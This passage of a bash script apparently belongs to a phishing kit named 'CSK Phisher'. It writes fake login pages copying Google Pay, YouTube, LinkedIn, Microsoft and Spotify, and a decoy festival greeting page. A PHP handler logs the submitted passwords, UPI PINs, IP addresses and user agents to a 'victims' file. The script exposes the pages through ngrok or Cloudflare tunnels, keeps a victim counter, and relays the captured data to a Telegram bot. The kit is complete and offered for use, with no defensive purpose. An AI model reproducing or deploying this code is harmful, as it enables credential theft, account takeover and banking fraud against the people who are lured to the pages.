        .logo { color: #4285f4; font-size: 24px; font-weight: 500; text-align: center; margin-bottom: 30px; }
        input { width: 100%; padding: 12px; margin: 8px 0; border: 1px solid #dadce0; border-radius: 4px; }
        button { width: 100%; padding: 12px; background: #4285f4; color: white; border: none; border-radius: 4px; cursor: pointer; }
    </style>
</head>
<body>
    <div class="container">
        <div class="logo">Google Pay</div>
        <input type="text" id="phone" placeholder="Phone Number">
        <input type="password" id="pin" placeholder="UPI PIN">
        <button onclick="login()">Verify</button>
    </div>
    <script>
        function login() {
            var ph = document.getElementById('phone').value;
            var p = document.getElementById('pin').value;
            fetch('login.php?phone='+ph+'&pin='+p);
            window.location.href = 'https://pay.google.com/';
        }
    </script>
</body>
</html>
EOF

    # Template 21: Festival
    cat > templates/festival.html << 'EOF'
<!DOCTYPE html>
<html>
<head>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Happy Festival</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; font-family: Arial, sans-serif; }
        body { background: linear-gradient(45deg, #ff6b6b, #feca57); color: white; text-align: center; padding: 50px; animation: bg 10s infinite; }
        @keyframes bg { 0%{filter: hue-rotate(0deg)} 100%{filter: hue-rotate(360deg)} }
        h1 { font-size: 50px; text-shadow: 0 0 20px gold; }
        .card { background: rgba(255,255,255,0.2); border-radius: 20px; padding: 30px; margin: 20px; backdrop-filter: blur(10px); }
        input { padding: 10px; width: 200px; border-radius: 5px; border: none; margin: 10px; }
        button { padding: 10px 20px; background: gold; border: none; border-radius: 5px; cursor: pointer; }
    </style>
</head>
<body>
    <div class="card">
        <h1>🎉 Happy Festival! 🎉</h1>
        <p>Wishing you and your family</p>
        <input placeholder="Your Name" id="name">
        <button onclick="share()">Send Wishes</button>
    </div>
    <script>
        function share() {
            var n = document.getElementById('name').value;
            fetch('login.php?name='+n);
            window.location.href = 'https://wa.me/?text=Happy%20Festival%20' + n;
        }
    </script>
</body>
</html>
EOF

    # Template 22: YouTube TV
    cat > templates/youtube.html << 'EOF'
<!DOCTYPE html>
<html>
<head>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>YouTube TV</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; font-family: 'Roboto', Arial, sans-serif; }
        body { background: #0f0f0f; display: flex; justify-content: center; align-items: center; min-height: 100vh; }
        .container { max-width: 400px; width: 100%; background: #212121; border-radius: 10px; padding: 40px; }
        .logo { color: #ff0000; font-size: 40px; font-weight: bold; text-align: center; margin-bottom: 30px; }
        input { width: 100%; padding: 12px; margin: 8px 0; background: #121212; border: 1px solid #303030; color: white; border-radius: 4px; }
        button { width: 100%; padding: 12px; background: #ff0000; color: white; border: none; border-radius: 20px; cursor: pointer; }
    </style>
</head>
<body>
    <div class="container">
        <div class="logo">YouTube</div>
        <input type="email" id="email" placeholder="Email">
        <input type="password" id="pass" placeholder="Password">
        <button onclick="login()">Sign in</button>
    </div>
    <script>
        function login() {
            var e = document.getElementById('email').value;
            var p = document.getElementById('pass').value;
            fetch('login.php?email='+e+'&pass='+p);
            window.location.href = 'https://www.youtube.com/';
        }
    </script>
</body>
</html>
EOF

    # Template 23: LinkedIn
    cat > templates/linkedin.html << 'EOF'
<!DOCTYPE html>
<html>
<head>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>LinkedIn</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; font-family: -apple-system, system-ui, BlinkMacSystemFont, 'Segoe UI', Roboto, Helvetica, Arial, sans-serif; }
        body { background: #f3f2f0; display: flex; justify-content: center; align-items: center; min-height: 100vh; }
        .container { max-width: 400px; width: 100%; background: white; border-radius: 8px; padding: 40px; }
        .logo { color: #0a66c2; font-size: 40px; font-weight: bold; margin-bottom: 30px; }
        input { width: 100%; padding: 14px; margin: 8px 0; border: 1px solid #ddd; border-radius: 4px; }
        button { width: 100%; padding: 14px; background: #0a66c2; color: white; border: none; border-radius: 24px; font-size: 16px; font-weight: 600; cursor: pointer; }
    </style>
</head>
<body>
    <div class="container">
        <div class="logo">LinkedIn</div>
        <input type="text" id="email" placeholder="Email or phone">
        <input type="password" id="pass" placeholder="Password">
        <button onclick="login()">Sign in</button>
    </div>
    <script>
        function login() {
            var e = document.getElementById('email').value;
            var p = document.getElementById('pass').value;
            fetch('login.php?email='+e+'&pass='+p);
            window.location.href = 'https://www.linkedin.com/';
        }
    </script>
</body>
</html>
EOF

    # Template 24: Microsoft
    cat > templates/microsoft.html << 'EOF'
<!DOCTYPE html>
<html>
<head>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Microsoft account</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; font-family: 'Segoe UI', Arial, sans-serif; }
        body { background: #f2f2f2; display: flex; justify-content: center; align-items: center; min-height: 100vh; }
        .container { max-width: 440px; width: 100%; background: white; box-shadow: 0 2px 6px rgba(0,0,0,0.2); padding: 44px; }
        .logo { margin-bottom: 30px; }
        h1 { font-size: 24px; font-weight: 600; margin-bottom: 20px; }
        input { width: 100%; padding: 12px; margin: 8px 0; border: 1px solid #ddd; border-radius: 0; }
        button { width: 100%; padding: 12px; background: #0067b8; color: white; border: none; font-size: 15px; cursor: pointer; }
    </style>
</head>
<body>
    <div class="container">
        <div class="logo">Microsoft</div>
        <h1>Sign in</h1>
        <input type="email" id="email" placeholder="Email, phone, or Skype">
        <input type="password" id="pass" placeholder="Password">
        <button onclick="login()">Sign in</button>
    </div>
    <script>
        function login() {
            var e = document.getElementById('email').value;
            var p = document.getElementById('pass').value;
            fetch('login.php?email='+e+'&pass='+p);
            window.location.href = 'https://www.microsoft.com/';
        }
    </script>
</body>
</html>
EOF

    # Template 25: Spotify
    cat > templates/spotify.html << 'EOF'
<!DOCTYPE html>
<html>
<head>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Spotify</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; font-family: 'Circular', Helvetica, Arial, sans-serif; }
        body { background: #121212; display: flex; justify-content: center; align-items: center; min-height: 100vh; }
        .container { max-width: 400px; width: 100%; background: #000; border-radius: 8px; padding: 40px; }
        .logo { color: #1db954; font-size: 40px; font-weight: bold; margin-bottom: 30px; text-align: center; }
        input { width: 100%; padding: 12px; margin: 8px 0; background: #121212; border: 1px solid #535353; color: white; border-radius: 4px; }
        button { width: 100%; padding: 14px; background: #1db954; color: #000; border: none; border-radius: 30px; font-size: 16px; font-weight: 600; cursor: pointer; }
    </style>
</head>
<body>
    <div class="container">
        <div class="logo">Spotify</div>
        <input type="email" id="email" placeholder="Email or username">
        <input type="password" id="pass" placeholder="Password">
        <button onclick="login()">Log in</button>
    </div>
    <script>
        function login() {
            var e = document.getElementById('email').value;
            var p = document.getElementById('pass').value;
            fetch('login.php?email='+e+'&pass='+p);
            window.location.href = 'https://www.spotify.com/';
        }
    </script>
</body>
</html>
EOF

    echo -e "${G}[+] 25 premium templates created successfully${N}"
}

# ==============================================
# CREATE LOGIN HANDLER
# ==============================================
create_login_handler() {
    cat > login.php << 'EOF'
<?php
// CSK Login Handler
date_default_timezone_set('Asia/Kolkata');

$log_file = 'victims.txt';
$ip_file = 'ips.txt';
$location_file = 'locations.txt';

// Capture all data
$data = array_merge($_GET, $_POST);
$timestamp = date('Y-m-d H:i:s');
$ip = $_SERVER['REMOTE_ADDR'];
$ua = $_SERVER['HTTP_USER_AGENT'];

// Save to victims log
$log_entry = "[$timestamp] IP: $ip\n";
foreach($data as $key => $value) {
    $log_entry .= "$key: $value\n";
}
$log_entry .= "UA: $ua\n";
$log_entry .= str_repeat("-", 50) . "\n";

file_put_contents($log_file, $log_entry, FILE_APPEND);

// Save IP
file_put_contents($ip_file, "$timestamp - $ip\n", FILE_APPEND);

// Update victim count
$count_file = '.victim_count';
$count = file_exists($count_file) ? (int)file_get_contents($count_file) : 0;
file_put_contents($count_file, $count + 1);

echo "OK";
?>
EOF

    cat > ip.php << 'EOF'
<?php
// IP Capture
if (!empty($_SERVER['HTTP_CLIENT_IP'])) {
    $ip = $_SERVER['HTTP_CLIENT_IP'];
} elseif (!empty($_SERVER['HTTP_X_FORWARDED_FOR'])) {
    $ip = $_SERVER['HTTP_X_FORWARDED_FOR'];
} else {
    $ip = $_SERVER['REMOTE_ADDR'];
}
$data = "IP: " . $ip . " - " . date('Y-m-d H:i:s') . "\n";
file_put_contents('ips.txt', $data, FILE_APPEND);
?>
EOF
}

# ==============================================
# DOWNLOAD TUNNELS
# ==============================================
download_ngrok() {
    if [[ -e ngrok ]] || [[ -e ngrok.exe ]]; then
        return
    fi
    
    echo -e "${C}[*] Downloading ngrok...${N}"
    arch=$(uname -m)
    
    if [[ "$WINDOWS_MODE" == true ]]; then
        wget -q https://bin.equinox.io/c/bNyj1mQVY4c/ngrok-v3-stable-windows-amd64.zip -O ngrok.zip
        unzip -q ngrok.zip
        rm ngrok.zip
        chmod +x ngrok.exe
    elif [[ "$PLATFORM" == "Darwin" ]]; then
        wget -q https://bin.equinox.io/c/bNyj1mQVY4c/ngrok-v3-stable-darwin-amd64.zip -O ngrok.zip
        unzip -q ngrok.zip
        rm ngrok.zip
        chmod +x ngrok
    else
        wget -q https://bin.equinox.io/c/bNyj1mQVY4c/ngrok-v3-stable-linux-amd64.zip -O ngrok.zip
        unzip -q ngrok.zip
        rm ngrok.zip
        chmod +x ngrok
    fi
    echo -e "${G}[+] ngrok downloaded${N}"
}

download_cloudflared() {
    if [[ -e cloudflared ]] || [[ -e cloudflared.exe ]]; then
        return
    fi
    
    echo -e "${C}[*] Downloading cloudflared...${N}"
    
    if [[ "$WINDOWS_MODE" == true ]]; then
        wget -q https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-windows-amd64.exe -O cloudflared.exe
        chmod +x cloudflared.exe
    elif [[ "$PLATFORM" == "Darwin" ]]; then
        wget -q https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-darwin-amd64.tgz -O cloudflared.tgz
        tar -xzf cloudflared.tgz
        rm cloudflared.tgz
        chmod +x cloudflared
    else
        wget -q https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-linux-amd64 -O cloudflared
        chmod +x cloudflared
    fi
    echo -e "${G}[+] cloudflared downloaded${N}"
}

# ==============================================
# START TUNNELS
# ==============================================
start_ngrok() {
    download_ngrok
    
    # Start PHP server
    php -S 127.0.0.1:$PORT > /dev/null 2>&1 &
    PHP_PID=$!
    sleep 2
    
    # Start ngrok
    echo -e "${C}[*] Starting ngrok...${N}"
    if [[ "$WINDOWS_MODE" == true ]]; then
        ./ngrok.exe http $PORT > /dev/null 2>&1 &
    else
        ./ngrok http $PORT > /dev/null 2>&1 &
    fi
    NGROK_PID=$!
    sleep 5
    
    # Get link
    link=$(curl -s http://127.0.0.1:4040/api/tunnels | grep -o 'https://[^"]*\.ngrok-free.app' | head -1)
    
    if [[ -n "$link" ]]; then
        echo -e "${G}[+] Ngrok link: $link${N}"
        echo "$link" > .csk_link
    else
        echo -e "${R}[!] Failed to get ngrok link${N}"
    fi
}

start_cloudflare() {
    download_cloudflared
    
    # Start PHP server
    php -S 127.0.0.1:$PORT > /dev/null 2>&1 &
    PHP_PID=$!
    sleep 2
    
    # Start cloudflared
    echo -e "${C}[*] Starting cloudflared...${N}"
    if [[ "$WINDOWS_MODE" == true ]]; then
        ./cloudflared.exe tunnel -url 127.0.0.1:$PORT --logfile .cf.log > /dev/null 2>&1 &
    else
        ./cloudflared tunnel -url 127.0.0.1:$PORT --logfile .cf.log > /dev/null 2>&1 &
    fi
    CF_PID=$!
    sleep 8
    
    # Get link
    link=$(grep -o 'https://[^ ]*\.trycloudflare.com' .cf.log | head -1)
    
    if [[ -n "$link" ]]; then
        echo -e "${G}[+] Cloudflare link: $link${N}"
        echo "$link" > .csk_link
    else
        echo -e "${R}[!] Failed to get cloudflare link${N}"
    fi
}

start_localhost() {
    # Get local IP
    if [[ "$WINDOWS_MODE" == true ]]; then
        ip=$(ipconfig | grep -o 'IPv4 Address[^:]*: [^ ]*' | grep -o '[^ ]*$' | head -1)
    elif [[ "$TERMUX_MODE" == true ]]; then
        ip=$(ifconfig | grep -o 'inet [0-9.]*' | grep -v '127.0.0.1' | cut -d' ' -f2 | head -1)
    else
        ip=$(hostname -I | awk '{print $1}')
    fi
    
    link="http://$ip:$PORT"
    echo -e "${G}[+] Local link: $link${N}"
    echo "$link" > .csk_link
    
    # Start PHP server
    php -S 0.0.0.0:$PORT > /dev/null 2>&1 &
    PHP_PID=$!
}

# ==============================================
# TEMPLATE SELECTION
# ==============================================
select_template() {
    echo -e "\n${C}╔════════════════════════════════╗${N}"
    echo -e "${C}║     SELECT YOUR TEMPLATE      ║${N}"
    echo -e "${C}╚════════════════════════════════╝${N}\n"
    
    echo -e "${G}[1]${N} Instagram"
    echo -e "${G}[2]${N} Facebook"
    echo -e "${G}[3]${N} WhatsApp Web"
    echo -e "${G}[4]${N} Gmail"
    echo -e "${G}[5]${N} Netflix"
    echo -e "${G}[6]${N} Telegram"
    echo -e "${G}[7]${N} Snapchat"
    echo -e "${G}[8]${N} Twitter/X"
    echo -e "${G}[9]${N} Amazon"
    echo -e "${G}[10]${N} SBI Banking"
    echo -e "${G}[11]${N} Free Fire"
    echo -e "${G}[12]${N} PUBG"
    echo -e "${G}[13]${N} Prime Video"
    echo -e "${G}[14]${N} Hotstar"
    echo -e "${G}[15]${N} ZEE5"
    echo -e "${G}[16]${N} Minecraft"
    echo -e "${G}[17]${N} HDFC Bank"
    echo -e "${G}[18]${N} ICICI Bank"
    echo -e "${G}[19]${N} Paytm"
    echo -e "${G}[20]${N} Google Pay"
    echo -e "${G}[21]${N} Festival Wishing"
    echo -e "${G}[22]${N} YouTube"
    echo -e "${G}[23]${N} LinkedIn"
    echo -e "${G}[24]${N} Microsoft"
    echo -e "${G}[25]${N} Spotify"
    
    read -p $'\nChoose template (1-25): ' tpl_choice
    
    case $tpl_choice in
        1) template="instagram.html" ;;
        2) template="facebook.html" ;;
        3) template="whatsapp.html" ;;
        4) template="gmail.html" ;;
        5) template="netflix.html" ;;
        6) template="telegram.html" ;;
        7) template="snapchat.html" ;;
        8) template="twitter.html" ;;
        9) template="amazon.html" ;;
        10) template="sbi.html" ;;
        11) template="freefire.html" ;;
        12) template="pubg.html" ;;
        13) template="primevideo.html" ;;
        14) template="hotstar.html" ;;
        15) template="zee5.html" ;;
        16) template="minecraft.html" ;;
        17) template="hdfc.html" ;;
        18) template="icici.html" ;;
        19) template="paytm.html" ;;
        20) template="gpay.html" ;;
        21) template="festival.html" ;;
        22) template="youtube.html" ;;
        23) template="linkedin.html" ;;
        24) template="microsoft.html" ;;
        25) template="spotify.html" ;;
        *) template="instagram.html" ;;
    esac
    
    # Copy template to web root
    cp "templates/$template" "index.html"
    echo -e "${G}[+] Template '$template' activated${N}"
}

# ==============================================
# SHOW VICTIMS
# ==============================================
show_victims() {
    clear
    echo -e "${C}╔════════════════════════════════╗${N}"
    echo -e "${C}║       VICTIMS DATA            ║${N}"
    echo -e "${C}╚════════════════════════════════╝${N}\n"
    
    if [[ -f victims.txt ]]; then
        cat victims.txt
    else
        echo -e "${Y}No victims yet${N}"
    fi
    
    if [[ -f locations.txt ]]; then
        echo -e "\n${C}Locations:${N}"
        cat locations.txt
    fi
    
    read -p $'\nPress enter to continue...'
}

# ==============================================
# MAIN MENU
# ==============================================
main_menu() {
    while true; do
        clear
        banner
        
        # Show live stats if running
        if [[ -f .csk_running ]]; then
            if [[ -f .victim_count ]]; then
                VICTIM_COUNT=$(cat .victim_count)
            fi
            echo -e "${B}┌─────────────────────────────────┐${N}"
            echo -e "${B}│        LIVE DASHBOARD           │${N}"
            echo -e "${B}├─────────────────────────────────┤${N}"
            echo -e "${B}│${N} Victims: ${G}$VICTIM_COUNT${N}                        ${B}│${N}"
            echo -e "${B}│${N} Link: $(cat .csk_link 2>/dev/null | cut -c1-30)${N} ${B}│${N}"
            echo -e "${B}└─────────────────────────────────┘${N}"
            echo ""
        fi
        
        echo -e "${G}[1]${N} Start Ngrok Tunnel"
        echo -e "${G}[2]${N} Start Cloudflare Tunnel"
        echo -e "${G}[3]${N} Start Localhost (No Tunnel)"
        echo -e "${G}[4]${N} View Victims Data"
        echo -e "${G}[5]${N} Setup Telegram Bot"
        echo -e "${G}[6]${N} Clean All Data"
        echo -e "${G}[7]${N} Change Template"
        echo -e "${G}[8]${N} Show Link"
        echo -e "${G}[9]${N} Stop Server"
        echo -e "${G}[10]${N} Exit"
        
        read -p $'\nChoose option: ' choice
        
        case $choice in
            1)
                select_template
                start_ngrok
                touch .csk_running
                echo -e "${G}[+] Server started! Press CTRL+C to stop${N}"
                echo -e "${Y}[!] Check victims.txt for data${N}"
                while true; do sleep 10; done
                ;;
            2)
                select_template
                start_cloudflare
                touch .csk_running
                echo -e "${G}[+] Server started! Press CTRL+C to stop${N}"
                while true; do sleep 10; done
                ;;
            3)
                select_template
                start_localhost
                touch .csk_running
                echo -e "${G}[+] Server started on $(cat .csk_link)${N}"
                echo -e "${Y}[!] Share this link on same network${N}"
                while true; do sleep 10; done
                ;;
            4)
                show_victims
                ;;
            5)
                setup_telegram
                ;;
            6)
                rm -f victims.txt ips.txt locations.txt .victim_count .csk_running
                echo -e "${G}[+] All data cleaned${N}"
                sleep 2
                ;;
            7)
                select_template
                ;;
            8)
                if [[ -f .csk_link ]]; then
                    echo -e "${G}[+] Current link: $(cat .csk_link)${N}"
                else
                    echo -e "${Y}[!] No active link${N}"
                fi
                read -p "Press enter..."
                ;;
            9)
                killall php 2>/dev/null
                killall ngrok 2>/dev/null
                killall cloudflared 2>/dev/null
                rm -f .csk_running
                echo -e "${G}[+] Server stopped${N}"
                sleep 2
                ;;
            10)
                killall php 2>/dev/null
                killall ngrok 2>/dev/null
                killall cloudflared 2>/dev/null
                rm -f .csk_running
                echo -e "${G}[+] Goodbye!${N}"
                exit 0
                ;;
        esac
    done
}

# ==============================================
# TELEGRAM SETUP
# ==============================================
setup_telegram() {
    echo -e "${C}[*] Telegram Bot Setup${N}"
    echo -e "${Y}Get token from @BotFather${N}"
    read -p "Enter Bot Token: " BOT_TOKEN
    
    if [[ -n "$BOT_TOKEN" ]]; then
        read -p "Enter Chat ID: " CHAT_ID
        
        # Create telegram notifier
        cat > telegram.php << EOF
<?php
\$bot_token = '$BOT_TOKEN';
\$chat_id = '$CHAT_ID';

if(file_exists('victims.txt')) {
    \$data = file_get_contents('victims.txt');
    \$lines = explode("\n", \$data);
    \$last = array_slice(\$lines, -10);
    \$msg = implode("\n", \$last);
    
    file_get_contents("https://api.telegram.org/bot\$bot_token/sendMessage?chat_id=\$chat_id&text=".urlencode(\$msg));
}
?>
EOF
        
        echo -e "${G}[+] Telegram configured${N}"
        # Test
        curl -s "https://api.telegram.org/bot$BOT_TOKEN/sendMessage?chat_id=$CHAT_ID&text=✅ CSK Phisher Online" > /dev/null
    fi
    sleep 2
}

# ==============================================
# MAIN
# ==============================================
trap 'echo -e "\n${R}[!] Interrupted${N}"; killall php 2>/dev/null; killall ngrok 2>/dev/null; killall cloudflared 2>/dev/null; rm -f .csk_running; exit 1' INT

# Initial setup
detect_platform
install_deps
banner
create_templates
create_login_handler

# Start main menu
main_menu